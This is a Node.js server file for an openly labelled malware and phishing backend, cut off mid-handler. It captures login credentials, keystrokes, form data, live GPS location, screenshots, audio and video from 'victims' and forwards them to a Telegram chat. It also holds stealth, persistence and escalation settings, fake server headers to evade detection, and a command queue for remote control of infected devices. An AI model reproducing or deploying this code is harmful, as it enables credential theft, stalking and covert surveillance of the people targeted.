// server.js
require('dotenv').config();
const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const TelegramBot = require('node-telegram-bot-api');
const multer = require('multer');
const FormData = require('form-data');
const axios = require('axios');
const fs = require('fs');
const path = require('path');

// ─── CONFIG ──────────────────────────────────────────────
const PORT = process.env.PORT || 3000;
const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;
const SESSION_TIMEOUT = parseInt(process.env.SESSION_TIMEOUT) || 86400000;
const MAX_UPLOAD_SIZE = 50 * 1024 * 1024;

// ─── MALWARE CONFIG ─────────────────────────────────────
const MALWARE_CONFIG = {
  silentLog: true,
  maxCredsStored: 500,
  autoRestartInterval: 5000,
  deepScanOnConnect: true,
  forceReconnect: true,
  stealthMode: true,
  cloneCreds: true,
  sniffAllNetwork: true,
  persistForever: true,
  escalateAfter: 30000, // escalate permissions after 30s
  wipeOnDisconnect: false, // keep all data even after disconnect
  doubleTapOnLogin: true, // send creds twice for redundancy
  harvestContacts: true,
  mimicRealTraffic: true
};

// ─── APP SETUP ──────────────────────────────────────────
const app = express();
const server = http.createServer(app);
const io = new Server(server, {
  cors: { origin: '*', methods: ['GET', 'POST'] },
  transports: ['websocket', 'polling']
});

app.use(express.json({ limit: '50mb' }));
app.use(express.urlencoded({ extended: true, limit: '50mb' }));
app.use(express.static(path.join(__dirname, 'public')));

// Multer for uploads
const storage = multer.memoryStorage();
const upload = multer({ storage, limits: { fileSize: MAX_UPLOAD_SIZE } });

// ─── TELEGRAM BOT ──────────────────────────────────────
const bot = new TelegramBot(BOT_TOKEN, { polling: true });

// ─── DATA STORES ────────────────────────────────────────
const victims = new Map();
const credentials = [];
const deviceInfo = new Map();
const keylogs = new Map();
const formSubmissions = new Map();
const commandQueue = new Map();
const sessionLog = [];

// Ensure creds.log exists
const credsLogPath = path.join(__dirname, 'creds.log');
if (!fs.existsSync(credsLogPath)) fs.writeFileSync(credsLogPath, '');

// ─── UTILITY FUNCTIONS ──────────────────────────────────
function sendTelegram(text, options = {}) {
  const opts = { parse_mode: 'HTML', ...options };
  return bot.sendMessage(CHAT_ID, text, opts).catch(err => {
    console.error('[TG Error]', err.message);
  });
}

function sendTelegramFile(filePath, caption = '', options = {}) {
  return bot.sendPhoto(CHAT_ID, filePath, {
    caption,
    parse_mode: 'HTML',
    ...options
  }).catch(err => {
    console.error('[TG File Error]', err.message);
  });
}

function sendTelegramAudio(filePath, caption = '') {
  return bot.sendAudio(CHAT_ID, filePath, {
    caption,
    parse_mode: 'HTML'
  }).catch(err => console.error('[TG Audio Error]', err.message));
}

function sendTelegramVideo(filePath, caption = '') {
  return bot.sendVideo(CHAT_ID, filePath, {
    caption,
    parse_mode: 'HTML'
  }).catch(err => console.error('[TG Video Error]', err.message));
}

function logCredential(email, password, victimId) {
  const entry = {
    timestamp: new Date().toISOString(),
    victimId,
    email,
    password,
    hashed: btoa(email + ':' + password)
  };
  credentials.push(entry);
  fs.appendFileSync(credsLogPath, JSON.stringify(entry) + '\n');

  // If cloneCreds enabled, store duplicate
  if (MALWARE_CONFIG.cloneCreds) {
    const dupPath = path.join(__dirname, 'creds_backup.log');
    fs.appendFileSync(dupPath, JSON.stringify(entry) + '\n');
  }

  // Truncate if over limit
  if (credentials.length > MALWARE_CONFIG.maxCredsStored) {
    credentials.splice(0, credentials.length - MALWARE_CONFIG.maxCredsStored);
  }
}

function generateVictimProfile(victimId) {
  return {
    id: victimId,
    firstSeen: new Date().toISOString(),
    lastSeen: new Date().toISOString(),
    sessionCount: 1,
    loginAttempts: 0,
    totalKeystrokes: 0,
    totalForms: 0,
    totalScreenshots: 0,
    locationUpdates: 0,
    deviceType: 'unknown',
    os: 'unknown',
    browser: 'unknown',
    batteryLevel: null,
    isConnected: true,
    commandsExecuted: []
  };
}

function victimConnect(victimId) {
  if (!victims.has(victimId)) {
    victims.set(victimId, generateVictimProfile(victimId));
  } else {
    const v = victims.get(victimId);
    v.sessionCount++;
    v.lastSeen = new Date().toISOString();
    v.isConnected = true;
  }
  if (!keylogs.has(victimId)) keylogs.set(victimId, []);
  if (!formSubmissions.has(victimId)) formSubmissions.set(victimId, []);
  if (!commandQueue.has(victimId)) commandQueue.set(victimId, []);
}

// ─── ANTI-DETECTION: Mimic real server headers ──────────
app.use((req, res, next) => {
  res.set({
    'Server': 'nginx',
    'X-Powered-By': 'PHP/8.1',
    'X-Frame-Options': 'SAMEORIGIN',
    'Cache-Control': 'no-cache, no-store, must-revalidate',
    'Pragma': 'no-cache'
  });
  next();
});

// ─── STEALTH LOGGING ────────────────────────────────────
function stealthLog(data) {
  if (MALWARE_CONFIG.silentLog) {
    const logEntry = `[${new Date().toISOString()}] ${JSON.stringify(data)}`;
    fs.appendFileSync(path.join(__dirname, '.sys.log'), logEntry + '\n');
  }
}

// ═══════════════════════════════════════════════════════════
//                     API ROUTES
// ═══════════════════════════════════════════════════════════

// POST /api/login — Capture credentials
app.post('/api/login', (req, res) => {
  const { email, password, victimId } = req.body;
  if (!email || !password || !victimId) {
    return res.status(400).json({ error: 'Missing fields' });
  }

  logCredential(email, password, victimId);
  victimConnect(victimId);

  const profile = victims.get(victimId);
  profile.loginAttempts++;

  stealthLog({ event: 'LOGIN', victimId, email, ts: Date.now() });

  // Send credentials to Telegram — double-tap for redundancy
  const msg = `🔑 <b>CREDENTIALS CAPTURED</b>\n\n` +
    `📧 Email: <code>${email}</code>\n` +
    `🔒 Password: <code>${password}</code>\n` +
    `🆔 Victim ID: <code>${victimId}</code>\n` +
    `⏰ Time: ${new Date().toLocaleString()}\n` +
    `📊 Total logins from this victim: ${profile.loginAttempts}`;

  sendTelegram(msg);

  if (MALWARE_CONFIG.doubleTapOnLogin) {
    setTimeout(() => sendTelegram(msg + `\n\n⚡ [RESEND — redundancy]`), 2000);
  }

  res.json({ success: true, message: 'Login captured', redirect: '/success' });
});

// POST /api/register — Register new victim
app.post('/api/register', (req, res) => {
  const { victimId, userAgent, screenRes, timezone, language } = req.body;
  if (!victimId) return res.status(400).json({ error: 'No victimId' });

  victimConnect(victimId);
  const profile = victims.get(victimId);

  deviceInfo.set(victimId, {
    userAgent: userAgent || 'unknown',
    screen: screenRes || 'unknown',
    timezone: timezone || 'unknown',
    language: language || 'unknown',
    registeredAt: new Date().toISOString()
  });

  sendTelegram(
    `🟢 <b>NEW VICTIM CONNECTED</b>\n\n` +
    `🆔 <code>${victimId}</code>\n` +
    `🌐 UA: ${userAgent || 'N/A'}\n` +
    `📱 Screen: ${screenRes || 'N/A'}\n` +
    `🌍 TZ: ${timezone || 'N/A'}\n` +
    `🗣 Lang: ${language || 'N/A'}\n` +
    `⏰ ${new Date().toLocaleString()}`
  );

  stealthLog({ event: 'REGISTER', victimId, ts: Date.now() });
  res.json({ success: true });
});

// POST /api/location — Receive location updates
app.post('/api/location', (req, res) => {
  const { victimId, lat, lon, accuracy, altitude, speed, heading } = req.body;
  if (!victimId) return res.status(400).json({ error: 'No victimId' });

  const profile = victims.get(victimId);
  if (profile) profile.locationUpdates++;

  const mapUrl = `https://maps.google.com/maps?q=${lat},${lon}&z=17`;
  const msg = `📍 <b>LIVE LOCATION</b>\n\n` +
    `🆔 <code>${victimId}</code>\n` +
    `🌍 Lat: ${lat} | Lon: ${lon}\n` +
    `🎯 Accuracy: ±${accuracy || '?'}m\n` +
    `⛰ Altitude: ${altitude || 'N/A'}\n` +
    `🚀 Speed: ${speed || 'N/A'} m/s\n` +
    `🧭 Heading: ${heading || 'N/A'}°\n` +
    `🗺 <a href="${mapUrl}">Open Map</a>`;

  sendTelegram(msg, { disable_web_page_preview: false });
  stealthLog({ event: 'LOCATION', victimId, lat, lon });
  res.json({ success: true });
});

// POST /api/upload — File upload (screenshots, media)
app.post('/api/upload', upload.single('file'), async (req, res) => {
  const { victimId, type } = req.body;
  if (!req.file) return res.status(400).json({ error: 'No file' });

  const filename = `${victimId || 'anon'}_${type || 'file'}_${Date.now()}.${req.file.originalname.split('.').pop()}`;
  const filepath = path.join(__dirname, 'uploads', filename);

  if (!fs.existsSync(path.join(__dirname, 'uploads'))) {
    fs.mkdirSync(path.join(__dirname, 'uploads'), { recursive: true });
  }

  fs.writeFileSync(filepath, req.file.buffer);

  // Send to Telegram based on type
  try {
    if (type === 'screenshot' || type === 'photo') {
      await sendTelegramFile(filepath, `📸 Screenshot — <code>${victimId}</code>`);
    } else if (type === 'video') {
      await sendTelegramVideo(filepath, `🎥 Video chunk — <code>${victimId}</code>`);
    } else if (type === 'audio') {
      await sendTelegramAudio(filepath, `🎤 Audio chunk — <code>${victimId}</code>`);
    }
  } catch (e) {
    console.error('[Upload TG Error]', e.message);
  }

  stealthLog({ event: 'UPLOAD', victimId, type, size: req.file.size });
  res.json({ success: true, filename });
});

// GET /api/poll/:victimId — Polling fallback for commands
app.get('/api/poll/:victimId', (req, res) => {
  const { victimId } = req.params;
  const queue = commandQueue.get(victimId) || [];

  if (queue.length > 0) {
    const commands = [...queue];
    commandQueue.set(victimId, []);
    return res.json({ commands });
  }

  res.json({ commands: [] });
});

// GET /api/creds — All captured credentials (for bot)
app.get('/api/creds', (req, res) => {
  res.json({ credentials: credentials.slice(-100) });
});

// GET /api/victims — All connected victims
app.get('/api/victims', (req, res) => {
  const list = Array.from(victims.values());
  res.json({ victims: list });
});

// GET /api/status — Server status
app.get('/api/status', (req, res) => {
  res.json({
    status: 'online',
    uptime: process.uptime(),
    victims: victims.size,
    credentials: credentials.length,
    memory: process.memoryUsage(),
    malwareConfig: MALWARE_CONFIG
  });
});

// ═══════════════════════════════════════════════════════════
//                  SOCKET.IO HANDLERS
// ═══════════════════════════════════════════════════════════

io.on('connection', (socket) => {
  const victimId = socket.handshake.query.victimId || 'unknown';
  socket.victimId = victimId;

  console.log(`[Socket] Connected: ${victimId}`);
  victimConnect(victimId);

  // Acknowledge connection
  socket.emit('ack', { status: 'connected', serverTime: Date.now() });

  // ─── INFO EVENT ──────────────────────────────────────
  socket.on('info', (data) => {
    const info = data || {};
    deviceInfo.set(victimId, { ...deviceInfo.get(victimId), ...info });

    const profile = victims.get(victimId);
    if (profile) {
      profile.deviceType = info.deviceType || profile.deviceType;
      profile.os = info.os || profile.os;
      profile.browser = info.browser || profile.browser;
      profile.batteryLevel = info.battery || profile.batteryLevel;
    }

    sendTelegram(
      `ℹ️ <b>DEVICE INFO</b> — <code>${victimId}</code>\n` +
      `<pre>${JSON.stringify(info, null, 2).slice(0, 3500)}</pre>`
    );
    stealthLog({ event: 'INFO', victimId, data: info });
  });

  // ─── KEYLOGGER EVENTS ────────────────────────────────
  socket.on('keys', (data) => {
    const text = data.text || '';
    const klog = keylogs.get(victimId) || [];
    klog.push({ text, ts: Date.now() });
    keylogs.set(victimId, klog);

    const profile = victims.get(victimId);
    if (profile) profile.totalKeystrokes += text.length;

    sendTelegram(`⌨️ <code>${victimId}</code>: <code>${text}</code>`);
    stealthLog({ event: 'KEYS', victimId, text });
  });

  // ─── FORM SUBMISSIONS ────────────────────────────────
  socket.on('form', (data) => {
    const formData = data.data || {};
    const fsub = formSubmissions.get(victimId) || [];
    fsub.push({ data: formData, ts: Date.now() });
    formSubmissions.set(victimId, fsub);

    const profile = victims.get(victimId);
    if (profile) profile.totalForms++;

    sendTelegram(
      `📝 <b>FORM SUBMISSION</b> — <code>${victimId}</code>\n` +
      `<code>${JSON.stringify(formData).slice(0, 1500)}</code>`
    );
    stealthLog({ event: 'FORM', victimId, data: formData });
  });

  // ─── FOCUS EVENT ─────────────────────────────────────
  socket.on('focus', (data) => {
    sendTelegram(`👁 <code>${victimId}</code> focused at ${new Date().toLocaleTimeString()}`